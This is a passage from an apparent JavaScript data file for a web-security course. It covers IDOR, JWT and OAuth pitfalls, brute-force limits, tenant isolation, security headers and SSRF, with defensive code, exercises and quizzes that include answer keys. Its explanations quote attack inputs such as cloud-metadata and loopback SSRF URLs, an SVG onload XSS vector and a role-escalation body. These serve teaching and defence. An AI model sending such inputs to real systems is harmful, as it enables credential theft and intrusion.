          realWorldUse: 'Scoping all tenant queries directly via `req.session.userId` and stripping protected `role`/`isAdmin` fields on profile updates.',
          explanation: [
            '**Authentication (`AuthN`)** answers *"Who are you?"*; **Authorization (`AuthZ`)** answers *"Are you allowed to touch THAT exact resource?"*. Checking `if (!req.user) return 401` ONLY checks AuthN — fetching `SELECT * FROM invoices WHERE id = req.params.id` exposes **IDOR** across peer tenants!',
            'Simultaneously, passing raw `req.body` into `User.update(id, req.body)` opens **Mass Assignment** (`{ bio: "hi", role: "admin" }`), letting attackers promote themselves silently unless writable fields are explicitly picked.'
          ],
          howItWorks: 'Include `AND tenant_id = $2` / `owner_id = $2` directly in database queries, never trust client-submitted `userId`/`role` in payloads, and derive actor identity exclusively from verified server sessions.',
          syntax: '// Safe Ownership Query: SELECT * FROM docs WHERE id = $1 AND owner_id = $2\n// Safe Update DTO:       const { name, bio } = req.body; (ignore role, plan, balance!)',
          keyRules: [
            'NEVER derive `userId` or `tenantId` from `req.body` or query parameters — read strictly from signed/verified server session tokens.',
            'UUIDs (`UUIDv4`) alone only add obscurity, NOT authorization — you STILL need explicit ownership enforcement!',
            'Explicitly destructure strictly allowed input fields during `POST`/`PUT` updates to crush Mass Assignment.'
          ],
          commonMistakes: [
            'Assuming replacing integer IDs `1, 2, 3` with random UUIDs solves IDOR cleanly (`leaked referer/logs still expose UUIDs -> missing AuthZ check leaks data!`).'
          ],
          terminology: [
            { term: 'IDOR / BOLA', definition: 'Broken Object-Level Authorization allowing authenticated User A to access User B’s records by altering resource IDs.' },
            { term: 'Mass Assignment', definition: 'Vulnerability letting callers overwrite protected model fields (`role`, `verified`, `balance`) via un-filtered `req.body` spreads.' },
            { term: 'Horizontal vs Vertical Escalation', definition: 'Horizontal accesses peer users’ data; Vertical climbs into elevated Admin capabilities.' }
          ],
          code: `function fetchInvoiceSecure(db, sessionUserId, invoiceId) {
  const inv = db.find(r => r.id === invoiceId);
  if (!inv || inv.ownerId !== sessionUserId) return '403_OR_404_DENIED';
  return \`INVOICE:\${inv.amount}\`;
}
const invoices = [{ id: 'inv_1', ownerId: 'u1', amount: 50 }, { id: 'inv_2', ownerId: 'u2', amount: 900 }];
console.log(fetchInvoiceSecure(invoices, 'u1', 'inv_1'), fetchInvoiceSecure(invoices, 'u1', 'inv_2'));`,
          expectedOutput: `INVOICE:50 403_OR_404_DENIED`,
          lineByLine: [
            { line: 'if (!inv || inv.ownerId !== sessionUserId)', explanation: 'Enforces object-level ownership strictly from the verified session actor before returning any row.' }
          ],
          exercise: {
            title: 'Mass Assignment Field Allowlister',
            question: 'Write `pickProfilePatch(body)` copying strictly `"displayName"` and `"bio"`, discarding rogue `"role"` or `"balance"` properties cleanly.',
            requirements: ['Copy only explicitly allowed mutable profile keys'],
            starterCode: `function pickProfilePatch(body) {
  // Return safe JSON string containing only displayName and bio (if present)
}
console.log(pickProfilePatch({ displayName: 'Avi', bio: 'Dev', role: 'admin', balance: 9999 }));`,
            hint: 'Build `clean = {}`; assign `if ("displayName" in body) clean.displayName = body.displayName;` and similarly `bio`.',
            testCases: [
              { input: '', expectedOutput: '{"displayName":"Avi","bio":"Dev"}' }
            ],
            solutionCode: `function pickProfilePatch(body) {
  const out = {};
  if ('displayName' in body) out.displayName = body.displayName;
  if ('bio' in body) out.bio = body.bio;
  return JSON.stringify(out);
}
console.log(pickProfilePatch({ displayName: 'Avi', bio: 'Dev', role: 'admin', balance: 9999 }));`,
            solutionExplanation: 'Explicitly dropping extra keys blocks privilege/balance tampering completely.'
          },
          mcqs: [
            { q: 'Logged-in Alice fetches `/api/orders/105` belonging to Bob and sees Bob’s receipt because handler only ran `if (!req.user) return 401`. This flaw is:', opts: ['XSS', 'IDOR / Broken Object-Level Authorization (BOLA)', 'Buffer Overflow', 'CSRF'], ans: 1, exp: 'Missing ownership comparison between resource `ownerId` and `req.user.id`.' },
            { q: 'Does switching integer `/orders/1` to `/orders/9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d` fix IDOR by itself?', opts: ['Yes 100%', 'No — UUIDs hide sequential guessing slightly yet still leak across referers/caches unless real server ownership AuthZ checks run!', 'Eliminates HTTPS', 'Prevents SQLi'], ans: 1, exp: 'UUIDs add obscurity, never real access control.' },
            { q: 'How does Mass Assignment happen in Node/Express `await User.update(id, req.body)`?', opts: ['Body overflows buffer', 'Attacker injects `{ "isAdmin": true }` into JSON body, silently elevating privileges inside DB update!', 'HTML breaks', 'CORS rejects PUT'], ans: 1, exp: 'Always whitelist explicitly allowed DTO fields.' },
            { q: 'Safest way to know WHICH user is deleting a post inside `DELETE /posts/:id`:', opts: ['Trust `req.body.userId`', 'Read `req.session.userId` from verified token/cookie AND include `AND author_id = $2` in SQL `DELETE`', 'Use URL `?author=me`', 'Read Referer'], ans: 1, exp: 'Atomic `WHERE id = $1 AND author_id = $2` enforces ownership natively.' },
            { q: 'Why do security teams return uniform `404 Not Found` (or generic `403`) on unauthorized foreign UUID probes?', opts: ['Saves bandwidth', 'Prevents confirming whether an unowned confidential UUID exists (`existence enumeration`)', 'Required by JSON', 'Faster cookies'], ans: 1, exp: 'Uniform responses deny oracle hints cleanly.' }
          ]
        },
        {
          id: 'sec-jwt-oauth-pitfalls',
          title: 'JWT Verification Traps & OAuth2 PKCE Flows',
          chapterTitle: 'JWT Signatures, `alg` Pinning & OAuth2 PKCE',
          difficulty: 'Intermediate',
          estimatedMinutes: 19,
          subtopics: ['JWT Signing != Encryption', 'Pinning Allowed `algorithms` (`RS256` vs `alg: none`)', 'Short Access + Rotating Refresh Tokens', 'OAuth2 + PKCE'],
          shortSummary: 'Avoid classic JWT vulnerabilities (`alg: none`, `HS256/RS256` key confusion, giant unencrypted PII payloads) and secure OAuth2 logins with `state` + `PKCE`.',
          whyImportant: 'Decoding JWT payloads works cleanly for anyone via Base64 (`no secrets in claims!`), and unpinned `jwt.verify()` breaks when attackers swap algorithms!',
          realWorldUse: 'Validating JWT `algorithms: ["RS256"]`, `iss`, `aud`, `exp`, and issuing OAuth2 Authorization Code + PKCE flows.',
          explanation: [
            '**JWTs are Base64url-encoded plaintext + cryptographic signature** — anyone inspecting network tabs reads all claims cleanly (`never store secrets/passwords in JWT payloads!`).',
            'Famous JWT bugs: accepting `alg: "none"` unsigned tokens, OR **RS256-to-HS256 Key Confusion** (attacker signs with public RSA key using HMAC-SHA256 when server doesn’t pin `algorithms: ["RS256"]`!). For SPAs/mobile OAuth2, always pair Authorization Code with **PKCE (`code_verifier` SHA-256 -> `code_challenge`)** and CSRF `state` validation.'
          ],
          howItWorks: 'Always pin expected signing `algorithms`, verify `exp`/`aud`/`iss` claims explicitly, keep access TTLs short (10–15m), and rotate opaque refresh tokens in HttpOnly cookies.',
          syntax: 'jwt.verify(tok, publicKey, { algorithms: ["RS256"], issuer: "auth.app", audience: "api" })',
          keyRules: [
            'JWT payload claims are readable by clients (`Base64` != encryption!) — keep tokens minimal and secret-free.',
            'ALWAYS explicitly specify `algorithms: ["RS256"]` (or `["HS256"]`) to block `alg: none` and RSA/HMAC key-confusion attacks!',
            'Always generate and verify `state` AND `PKCE` (`code_challenge`) in OAuth2 Authorization Code flows.'
          ],
          commonMistakes: [
            'Calling `jwt.decode(token)` thinking it verifies the cryptographic signature (`decode()` skips verification completely!).'
          ],
          terminology: [
            { term: 'JWT Key Confusion', definition: 'Trick forcing an asymmetric `RS256` verifier to evaluate `HS256` using the public key as HMAC secret unless `algorithms` is pinned.' },
            { term: 'PKCE (Proof Key for Code Exchange)', definition: 'OAuth2 safeguard binding authorization codes cleanly to a client-held random `code_verifier` preventing code interception.' },
            { term: '`jwt.decode` vs `jwt.verify`', definition: 'Decode merely splits Base64 JSON without verification; Verify enforces signature and expiry claims.' }
          ],
          code: `function verifyJwtClaims(header, payload, expectedIss, nowSec) {
  if (header.alg !== 'RS256') return 'REJECT_ALG';
  if (payload.iss !== expectedIss) return 'REJECT_ISS';
  if (!payload.exp || nowSec >= payload.exp) return 'REJECT_EXPIRED';
  return 'VALID_TOKEN';
}
console.log(verifyJwtClaims({ alg: 'none' }, { iss: 'auth', exp: 9999 }, 'auth', 100));
console.log(verifyJwtClaims({ alg: 'RS256' }, { iss: 'auth', exp: 9999 }, 'auth', 100));`,
          expectedOutput: `REJECT_ALG
VALID_TOKEN`,
          lineByLine: [
            { line: "if (header.alg !== 'RS256') return 'REJECT_ALG';", explanation: 'Pins exact expected cryptographic suite before validating keys.' }
          ],
          exercise: {
            title: 'OAuth2 State CSRF Check',
            question: 'Return `"EXCHANGE_CODE"` only if callback `returnedState` exists and strictly equals saved `sessionState`, else `"ABORT_CSRF"`.',
            requirements: ['Guard OAuth callback against login-CSRF session mixing'],
            starterCode: `function validateOAuthCallback(returnedState, sessionState) {
  // Reject missing or mismatched OAuth state parameters
}
console.log(validateOAuthCallback('st_99', 'st_99'), validateOAuthCallback('bad', 'st_99'));`,
            hint: 'Return `Boolean(returnedState) && returnedState === sessionState ? "EXCHANGE_CODE" : "ABORT_CSRF"`.',
            testCases: [
              { input: '', expectedOutput: 'EXCHANGE_CODE ABORT_CSRF' }
            ],
            solutionCode: `function validateOAuthCallback(returnedState, sessionState) {
  return returnedState && returnedState === sessionState ? 'EXCHANGE_CODE' : 'ABORT_CSRF';
}
console.log(validateOAuthCallback('st_99', 'st_99'), validateOAuthCallback('bad', 'st_99'));`,
            solutionExplanation: 'OAuth `state` prevents attackers from binding their account into a victim’s browser session.'
          },
          mcqs: [
            { q: 'Dangerous mistake made by developers calling `const user = jwt.decode(authHeader)` inside middleware:', opts: ['Throws syntax error', '`jwt.decode()` ONLY Base64-parses JSON without verifying the signature — attackers can forge `{ role: "admin" }` trivially!', 'Expires too fast', 'Encrypts header'], ans: 1, exp: 'Never authenticate on unverified `decode()` payloads; always call `verify()`.' },
            { q: 'Why explicitly pass `algorithms: ["RS256"]` to JWT verification libraries?', opts: ['Faster CPU', 'Blocks `alg: none` bypasses and `RS256 -> HS256` public-key confusion attacks', 'Shortens token', 'Enables cookies'], ans: 1, exp: 'Unconstrained verifiers trust attacker-controlled `header.alg` strings!' },
            { q: 'If a JWT payload says `{ "userId": 42, "ssn": "123-45-6789" }`, can anyone reading network traffic read `"ssn"`?', opts: ['No, JWS encrypts everything', 'Yes! Standard JWTs are only Base64url-encoded plaintext + signature, NOT encrypted!', 'Only server reads it', 'Hidden via HTTP'], ans: 1, exp: 'Treat signed JWT claims as completely public text.' },
            { q: 'What attack does OAuth2 **PKCE** (`code_challenge` / `code_verifier`) stop on SPAs and mobile apps?', opts: ['SQLi', 'Intercepted `authorization_code` theft where rogue apps swap leaked auth codes for access tokens', 'XSS', 'Buffer overflow'], ans: 1, exp: 'Only the client holding original secret `code_verifier` exchanges the code cleanly.' },
            { q: 'Why keep stateless JWT access expiries short (5–15 min) paired with revocable refresh cookies?', opts: ['No logout problem', 'Stateless JWTs cannot be easily individually revoked before `exp` expires unless checked against a denylist', 'Saves Base64', 'Blocks CORS'], ans: 1, exp: 'Short access TTLs bound compromised token windows while refresh rotation catches stolen sessions.' }
          ]
        },
        {
          id: 'sec-bruteforce-enumeration',
          title: 'Brute-Force Defenses, Rate Limits & Anti-Enumeration',
          chapterTitle: 'Credential Stuffing, OTP Throttling & Anti-Enumeration',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Credential Stuffing Defense', 'Prevent Account Lockout DoS', 'Constant-Response Login Errors', '6-Digit OTP Exponential Throttle'],
          shortSummary: 'Stop brute-force OTP and credential-stuffing attacks cleanly using multi-key IP + account rate limits without letting attackers enumerate registered emails or lock innocent users out.',
          whyImportant: 'Naive "lock account permanently after 5 failed tries" lets any troll lock out the CEO account cleanly in 5 seconds, while different login errors reveal which emails exist!',
          realWorldUse: 'Returning uniform `"Invalid credentials"` responses and throttling per `(ip, email)` cleanly on login & OTP verification.',
          explanation: [
            '**Credential Stuffing** blasts leaked password pairs from past breaches against login endpoints automatically. Defend via rate limits keyed by **BOTH IP AND normalized username/email**, sliding delays/CAPTCHA triggers on spikes, and **1-way breach checking** (`HaveIBeenPwned` k-anonymity).',
            '**Anti-Enumeration**: `/login` and `/forgot-password` must ALWAYS return identical generic text (`"If an account exists, reset sent"`) AND perform dummy password hash work on missing emails so attackers cannot infer valid accounts via timing or wording!'
          ],
          howItWorks: 'Throttle OTP attempts strictly (e.g., max 5 tries -> invalidate current OTP cleanly instead of forever locking account), normalize failure text, and balance timing with dummy hashing.',
          syntax: 'Login Fail (Wrong Password OR Unknown Email) -> IDENTICAL "Invalid email or password" + constant-ish Argon2 dummy work!',
          keyRules: [
            'Never return distinct `"Email not found"` vs `"Wrong password"` errors on login or forgot-password endpoints.',
            'On 5 failed 6-digit OTP guesses, **invalidate and expire that OTP code** cleanly instead of locking the entire account forever.',
            'Rate-limit logins cleanly per `(ip)` AND per `(ip, account)` so attackers rotating IPs or rotating targets both choke.'
          ],
          commonMistakes: [
            'Returning `"Reset sent!"` in 2ms for unknown emails vs 280ms (`Argon2` / SMTP) for real emails — timing channel leaks registered accounts!'
          ],
          terminology: [
            { term: 'Account Enumeration', definition: 'Inferring whether an email/username exists in a system via differing error text, HTTP status, or response timing.' },
            { term: 'Credential Stuffing', definition: 'Automated replay of leaked username/password pairs harvested from unrelated third-party breaches.' },
            { term: 'OTP Token Invalidation', definition: 'Burning an active short-lived verification code cleanly after N bad attempts (`requiring fresh resend`) to prevent 10^6 brute guessing.' }
          ],
          code: `function verifyOtpAttempt(state, codeGuess) {
  if (state.invalidated || state.attempts >= 5) return 'OTP_BURNED_REQUEST_NEW';
  state.attempts++;
  if (codeGuess === state.expected) return 'OTP_VERIFIED';
  if (state.attempts >= 5) state.invalidated = true;
  return 'INVALID_CODE';
}
const s = { expected: '482910', attempts: 0, invalidated: false };
for (let i = 0; i < 4; i++) verifyOtpAttempt(s, '000000');
console.log(verifyOtpAttempt(s, '000000'), verifyOtpAttempt(s, '482910'));`,
          expectedOutput: `INVALID_CODE OTP_BURNED_REQUEST_NEW`,
          lineByLine: [
            { line: 'if (state.attempts >= 5) state.invalidated = true;', explanation: 'Cuts off 1,000,000-combination brute-force guesses cleanly at attempt 5!' }
          ],
          exercise: {
            title: 'Uniform Login Response Normalizer',
            question: 'Write `loginResponse(userExists, passwordOk)` returning identical `"Invalid credentials"` for BOTH missing users and wrong passwords, or `"OK"` strictly when both pass.',
            requirements: ['Eliminate email existence enumeration cleanly'],
            starterCode: `function loginResponse(userExists, passwordOk) {
  // Never distinguish missing user from bad password
}
console.log(loginResponse(false, false), '|', loginResponse(true, false), '|', loginResponse(true, true));`,
            hint: 'Return `userExists && passwordOk ? "OK" : "Invalid credentials"`.',
            testCases: [
              { input: '', expectedOutput: 'Invalid credentials | Invalid credentials | OK' }
            ],
            solutionCode: `function loginResponse(userExists, passwordOk) {
  return userExists && passwordOk ? 'OK' : 'Invalid credentials';
}
console.log(loginResponse(false, false), '|', loginResponse(true, false), '|', loginResponse(true, true));`,
            solutionExplanation: 'Prevents attackers from scraping registered customer email lists via `/login` probes.'
          },
          mcqs: [
            { q: 'Why does invalidating a 6-digit OTP after 5 failed attempts beat permanently locking out the whole user account for 24 hours?', opts: ['No difference', 'Blocks brute-force OTP guessing cleanly (`5 / 1,000,000`) while preventing attackers from DoS-locking victim accounts intentionally!', 'Saves SQL rows', 'Bypasses email'], ans: 1, exp: 'Locking accounts globally turns security controls into denial-of-service weapons.' },
            { q: 'How can `/login` leak which company emails hold accounts EVEN WHEN returning identical text `"Invalid credentials"`?', opts: ['Cookie name', 'Returning in `2ms` when email doesn’t exist vs `250ms` running Argon2 password check when email exists!', 'CSS margins', 'HTTPS cipher'], ans: 1, exp: 'Perform constant dummy hash verification when user is absent.' },
            { q: 'Why throttle logins using BOTH per-IP AND per-target-email sliding counters?', opts: ['Double logs', 'Per-IP slows proxy botnets slightly less while per-account catches distributed botnet stuffing targeting 1 victim across 1,000 IPs', 'Faster SQL', 'Uses less RAM'], ans: 1, exp: 'Covers both single-source password spraying and multi-IP stuffing.' },
            { q: 'Safe response wording for `POST /auth/forgot-password`:', opts: ['`"No account registered under bob@x.com"`', '`"If an account matches that address, a reset link has been sent."`', '`"Wait, wrong email"`', 'HTTP 404 for unknown'], ans: 1, exp: 'Identical status and wording stop silent email harvesting.' },
            { q: 'How does `HaveIBeenPwned` k-anonymity API safely check leaked passwords without uploading your raw password?', opts: ['Uploads full plaintext', 'Sends ONLY the first 5 hex characters of `SHA1(password)` and matches the suffix locally!', 'Uses HTTP', 'Stores cookies'], ans: 1, exp: 'Keeps plaintext passwords private while screening billions of leaked entries.' }
          ]
        },
        {
          id: 'sec-rbac-abac-tenant',
          title: 'Multi-Tenant RBAC, ABAC & Policy Isolation Engines',
          chapterTitle: 'RBAC, Tenant Boundaries & Zero-Trust AuthZ',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Role-Based vs Attribute-Based (ABAC)', 'Organization Scope Leakage', 'Row-Level Security Concept', 'Immutable Audit Trails'],
          shortSummary: 'Design multi-tenant RBAC/ABAC checks enforcing strict `orgId` tenant isolation alongside permission rules so admins in Org A never view Org B.',
          whyImportant: 'Global `isAdmin === true` checks without verifying `user.orgId === target.orgId` expose devastating cross-tenant SaaS data leaks!',
          realWorldUse: 'Guarding B2B SaaS workspaces (`orgId`) inside API policies and Postgres Row-Level Security.',
          explanation: [
            '**RBAC (Role-Based Access Control)** binds permissions (`invoice:read`) cleanly onto roles (`BillingViewer`). **ABAC (Attribute-Based)** adds contextual attributes: *"Allow `edit` ONLY IF `user.orgId === doc.orgId` AND `doc.status !== \'LOCKED\'` AND `user.id === doc.ownerId`"*!',
            'Always bind tenant scoping (`orgId`) into centralized repository scopes or DB **Row-Level Security (`RLS`)** rather than hoping 60 individual routes remember `WHERE org_id = $1`.'
          ],
          howItWorks: 'Enforce strict `actor.orgId === resource.orgId` BEFORE checking role flags (`even OrgAdmin of Tenant A has zero rights on Tenant B!`), and log sensitive mutations to append-only audit logs.',
          syntax: 'Tenant Check FIRST: if (actor.orgId !== resource.orgId) return DENY;\nPermission Check NEXT: if (!perms.has(action)) return DENY;',
          keyRules: [
            'Enforce Tenant Isolation (`actor.orgId === resource.orgId`) unconditionally BEFORE checking roles — an `admin` role strictly applies inside THEIR org!',
            'Centralize authorization checks in shared policy/repository helpers instead of copying `if (user.role === ...)` across 40 routes.',
            'Audit role grants, API key creations, and tenant exports cleanly.'
          ],
          commonMistakes: [
            'Writing `if (user.role === "admin" || doc.orgId === user.orgId)` — letting an Admin of Org A access Org B’s documents!'
          ],
          terminology: [
            { term: 'Cross-Tenant Leak', definition: 'Authorized role check passing globally across different customer organizations due to missing `orgId` verification.' },
            { term: 'ABAC (Attribute-Based Access Control)', definition: 'Evaluating dynamic user, resource, and environment predicates (`owner`, `org`, `status`) alongside roles.' },
            { term: 'Row-Level Security (RLS)', definition: 'Database-enforced predicate automatically filtering every query by `current_setting(\'app.tenant_id\')`.' }
          ],
          code: `function canAccessDoc(actor, doc, perm) {
  if (!actor || !doc || actor.orgId !== doc.orgId) return false;
  if (actor.orgRole === 'org_admin') return true;
  return perm === 'read' || doc.authorId === actor.id;
}
console.log(
  canAccessDoc({ id: 'u1', orgId: 'orgA', orgRole: 'org_admin' }, { orgId: 'orgB', authorId: 'u2' }, 'read'),
  canAccessDoc({ id: 'u1', orgId: 'orgA', orgRole: 'org_admin' }, { orgId: 'orgA', authorId: 'u2' }, 'write')
);`,
          expectedOutput: `false true`,
          lineByLine: [
            { line: 'if (!actor || !doc || actor.orgId !== doc.orgId) return false;', explanation: 'Tenant guard executes FIRST so even `org_admin` in Org A is blocked cleanly from Org B.' }
          ],
          exercise: {
            title: 'ABAC Published Draft Policy',
            question: 'Allow `"read"` if `doc.published === true` OR `actor.id === doc.authorId`; enforce strict `actor.orgId === doc.orgId` always.',
            requirements: ['Verify tenant isolation prior to published/ownership ABAC rule'],
            starterCode: `function canReadArticle(actor, doc) {
  // Tenant match mandatory, then published OR author
}
console.log(canReadArticle({ id: 'u2', orgId: 'o1' }, { orgId: 'o1', authorId: 'u1', published: false }));
console.log(canReadArticle({ id: 'u1', orgId: 'o1' }, { orgId: 'o1', authorId: 'u1', published: false }));`,
            hint: 'Check `actor.orgId === doc.orgId && (doc.published || actor.id === doc.authorId)`.',
            testCases: [
              { input: '', expectedOutput: 'false\ntrue' }
            ],
            solutionCode: `function canReadArticle(actor, doc) {
  return actor.orgId === doc.orgId && (doc.published || actor.id === doc.authorId);
}
console.log(canReadArticle({ id: 'u2', orgId: 'o1' }, { orgId: 'o1', authorId: 'u1', published: false }));
console.log(canReadArticle({ id: 'u1', orgId: 'o1' }, { orgId: 'o1', authorId: 'u1', published: false }));`,
            solutionExplanation: 'Combines contextual ABAC visibility flags cleanly with hard multi-tenant isolation.'
          },
          mcqs: [
            { q: 'Dangerous bug inside `if (user.role === "admin" || doc.orgId === user.orgId)`:', opts: ['Too slow', 'Admin from Tenant A evaluates `true` immediately before reaching `doc.orgId === user.orgId`, leaking ALL customers’ docs!', 'Syntax error', 'Fails reads'], ans: 1, exp: 'Enforce `actor.orgId === doc.orgId` as a mandatory `&&` precondition first!' },
            { q: 'Why pair database Row-Level Security (RLS) alongside API auth checks in B2B SaaS?', opts: ['Skips indexes', 'Provides automated Defense-in-Depth so forgetting one `WHERE org_id` in a new endpoint never leaks cross-tenant rows', 'Replaces TLS', 'Removes backups'], ans: 1, exp: 'DB-level isolation backs up application authorization middleware.' },
            { q: 'When does ABAC surpass pure static RBAC?', opts: ['Small CLI', 'Rules depending on runtime attributes ("author can edit ONLY own draft while status === DRAFT")', 'Login hashes', 'DNS TTL'], ans: 1, exp: 'Attribute checks capture ownership and lifecycle states naturally.' },
            { q: 'Why log `actorId, targetId, action, timestamp` to append-only audit streams on permission changes?', opts: ['Speeds JS', 'Enables forensic accountability if an insider or compromised admin alters roles', 'Replaces passwords', 'Stops XSS'], ans: 1, exp: 'Tamper-resistant audit logs prove who changed privileges when.' },
            { q: 'Centralizing authorization inside `Policy.can(actor, action, resource)` beats scattered `if` statements because:', opts: ['Shorter URLs', 'Single testable policy surface audited easily instead of 50 slightly different route checks', 'Faster SQL', 'Blocks bots'], ans: 1, exp: 'Eliminates subtle missing-check drift across endpoints.' }
          ]
        }
      ]
    },
    {
      id: 'sec-m3-appsec-infra',
      title: 'Module 3: SSRF, Cryptography, Supply Chain & Headers',
      description: 'Stop Server-Side Request Forgery (SSRF), avoid broken crypto modes (ECB), lock down dependency pipelines, and enforce strict security headers.',
      topics: [
        {
          id: 'sec-supply-headers',
          title: 'Security Headers (HSTS, CSP, Frame) & Supply Chain Safety',
          chapterTitle: 'Browser Security Headers & Dependency Integrity',
          difficulty: 'Intermediate',
          estimatedMinutes: 17,
          subtopics: ['Strict-Transport-Security (HSTS)', 'X-Content-Type-Options: nosniff', 'Clickjacking (`frame-ancestors`)', 'SRI Subresource Integrity & Lockfiles'],
          shortSummary: 'Lock down clickjacking, MIME sniffing, SSL stripping, and tampered CDN third-party scripts using standard HTTP security headers and Subresource Integrity (`integrity="sha384-..."`).',
          whyImportant: 'Shipping third-party CDN scripts without SRI or leaving pages embeddable inside hidden `<iframe>` layers leaves login pages exposed to clickjacking and CDN compromises.',
          realWorldUse: 'Configuring Helmet/Nginx production response headers (`HSTS`, `nosniff`, `frame-ancestors \'none\'`) and verifying SRI hashes.',
          explanation: [
            'Critical defensive headers: **`Strict-Transport-Security`** pins HTTPS against SSL downgrade proxies; **`X-Content-Type-Options: nosniff`** stops browsers from executing uploaded `.txt`/image files mistakenly as JS; **CSP `frame-ancestors \'none\'`** (plus legacy `X-Frame-Options: DENY`) crushes Clickjacking overlays.',
            '**Subresource Integrity (SRI)** embeds a cryptographic hash (`integrity="sha384-..."`) on external script/style tags so even a hacked CDN cannot serve modified JavaScript.'
          ],
          howItWorks: 'Apply global security response headers at the reverse proxy/gateway edge, enforce exact `sha384` hashes on third-party CDN embeds, and pin dependency lockfiles in CI.',
          syntax: "Strict-Transport-Security: max-age=31536000; includeSubDomains\nX-Content-Type-Options: nosniff\nContent-Security-Policy: frame-ancestors 'none'",
          keyRules: [
            'Set `X-Content-Type-Options: nosniff` universally across all static and API responses.',
            'Serve untrusted user-uploaded files from a separate isolated domain (`usercontent.example-cdn.com`) with `Content-Disposition: attachment`!',
            'Include Subresource Integrity (`integrity="sha384-..." crossorigin="anonymous"`) on any third-party CDN script/CSS.'
          ],
          commonMistakes: [
            'Serving user-uploaded HTML/SVG files inline directly off your primary authenticated origin domain (instant full Stored XSS via `<svg onload=...>`)!'
          ],
          terminology: [
            { term: 'Clickjacking', definition: 'Overlaying transparent frames atop hidden banking/settings buttons to hijack unwitting user clicks.' },
            { term: 'MIME Sniffing', definition: 'Browser guessing response content type (`JS/HTML`) from file bytes instead of trusting `Content-Type` header unless blocked by `nosniff`.' },
            { term: 'Subresource Integrity (SRI)', definition: 'Cryptographic hash check ensuring external CDN scripts execute only if bytes match expected digest.' }
          ],
          code: `function auditSecurityHeaders(headers) {
  const required = ['strict-transport-security', 'x-content-type-options', 'content-security-policy'];
  const missing = required.filter(h => !headers[h]);
  return missing.length ? \`MISSING:\${missing.join(',')}\` : 'HARDENED';
}
console.log(auditSecurityHeaders({ 'strict-transport-security': 'max-age=31536000', 'x-content-type-options': 'nosniff' }));`,
          expectedOutput: `MISSING:content-security-policy`,
          lineByLine: [
            { line: 'const missing = required.filter(h => !headers[h]);', explanation: 'Verifies edge security response headers cleanly during integration smoke tests.' }
          ],
          exercise: {
            title: 'Upload MIME + SVG XSS Filter',
            question: 'Allow strictly safe raster types `["image/png", "image/jpeg"]`; block `"image/svg+xml"` and `"text/html"` (`"BLOCK_ACTIVE_UPLOAD"` vs `"ALLOW_RASTER"`).',
            requirements: ['Reject SVG/HTML uploads containing inline `<script>` / `onload` hazards cleanly'],
            starterCode: `function validateUploadMime(mime) {
  // Allow image/png or image/jpeg only
}
console.log(validateUploadMime('image/png'), validateUploadMime('image/svg+xml'));`,
            hint: 'Allow only `mime === "image/png" || mime === "image/jpeg"`.',
            testCases: [
              { input: '', expectedOutput: 'ALLOW_RASTER BLOCK_ACTIVE_UPLOAD' }
            ],
            solutionCode: `function validateUploadMime(mime) {
  return mime === 'image/png' || mime === 'image/jpeg' ? 'ALLOW_RASTER' : 'BLOCK_ACTIVE_UPLOAD';
}
console.log(validateUploadMime('image/png'), validateUploadMime('image/svg+xml'));`,
            solutionExplanation: 'SVGs are full XML documents supporting embedded JS; isolate or rasterize strictly.'
          },
          mcqs: [
            { q: 'Why does serving user-uploaded `.svg` files inline on your primary origin `app.com/uploads/avatar.svg` trigger full Stored XSS?', opts: ['SVG is too large', 'SVG supports embedded `<script>` and `onload=` event attributes executing directly in `app.com` origin!', 'PNG blocks TLS', 'CSS breaks'], ans: 1, exp: 'Host user uploads on a distinct sandbox origin with `Content-Disposition: attachment`.' },
            { q: 'Which header stops browsers from sniffing an uploaded `.txt` containing JS code and running it as a script?', opts: ['`HSTS`', '`X-Content-Type-Options: nosniff`', '`Referrer-Policy`', '`Cache-Control`'], ans: 1, exp: 'Forces strict adherence to server-declared `Content-Type`.' },
            { q: 'Modern CSP directive replacing legacy `X-Frame-Options: DENY` against Clickjacking:', opts: ['`script-src *`', '`frame-ancestors \'none\'`', '`img-src data:`', '`object-src self`'], ans: 1, exp: 'Stops external malicious pages from embedding your UI inside hidden iframes.' },
            { q: 'What protection does `integrity="sha384-..."` (SRI) provide on external CDN `<script>` embeds?', opts: ['Compress bundle', 'Browser aborts execution if a compromised CDN alters even 1 byte of the script', 'Adds cache TTL', 'Avoids CORS'], ans: 1, exp: 'Cryptographic integrity blocks CDN supply-chain tampering.' },
            { q: 'Purpose of `Strict-Transport-Security: max-age=31536000; includeSubDomains`:', opts: ['Caches CSS', 'Forces browsers to connect strictly via HTTPS immediately, closing initial plaintext HTTP SSL-strip attacks', 'Disables cookies', 'Resets DNS'], ans: 1, exp: 'Instructs browser never to downgrade to unencrypted HTTP.' }
          ]
        },
        {
          id: 'sec-ssrf-internal-network',
          title: 'Server-Side Request Forgery (SSRF) & Webhook URL Guards',
          chapterTitle: 'Blocking Private-IP SSRF & DNS Rebinding',
          difficulty: 'Intermediate',
          estimatedMinutes: 19,
          subtopics: ['Cloud Metadata (`169.254.169.254`) Risk', 'Blocking Private RFC 1918 & Loopback Ranges', 'Redirect Bypass & DNS Rebinding', 'Explicit Egress Allowlists'],
          shortSummary: 'Prevent users supplying URLs ("import avatar URL", "webhook callback") from tricking your server into querying internal cloud metadata or private VPC endpoints (**SSRF**).',
          whyImportant: 'Fetching user-supplied URLs straight from AWS/GCP servers without blocking `169.254.169.254` or `127.0.0.1` lets attackers steal IAM role credentials cleanly!',
          realWorldUse: 'Validating resolved IP addresses cleanly before outbound webhook/image-fetcher sockets connect.',
          explanation: [
            '**SSRF (Server-Side Request Forgery)** occurs when your backend performs outbound HTTP requests to attacker-supplied targets (`webhookUrl`, `fetchPreviewUrl`). Attackers pass `http://169.254.169.254/latest/meta-data/` or `http://127.0.0.1:6379/` to probe private cloud credentials and internal Redis/DB servers hidden inside your VPC!',
            'Robust protection checks URL scheme (`https:` only), resolves DNS cleanly to an IP BEFORE dialing, rejects RFC 1918 private (`10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`), link-local (`169.254.0.0/16`), and loopback (`127.0.0.0/8`, `::1`), AND disables unverified automatic HTTP 302 redirects (which could bounce public URL -> `169.254.169.254`!).'
          ],
          howItWorks: 'Validate scheme strictly (`https:`), check resolved literal IP against blocked CIDR tables cleanly at socket connect time (`avoid TOCTOU DNS rebinding!`), and disable auto-redirects unless re-validated per hop.',
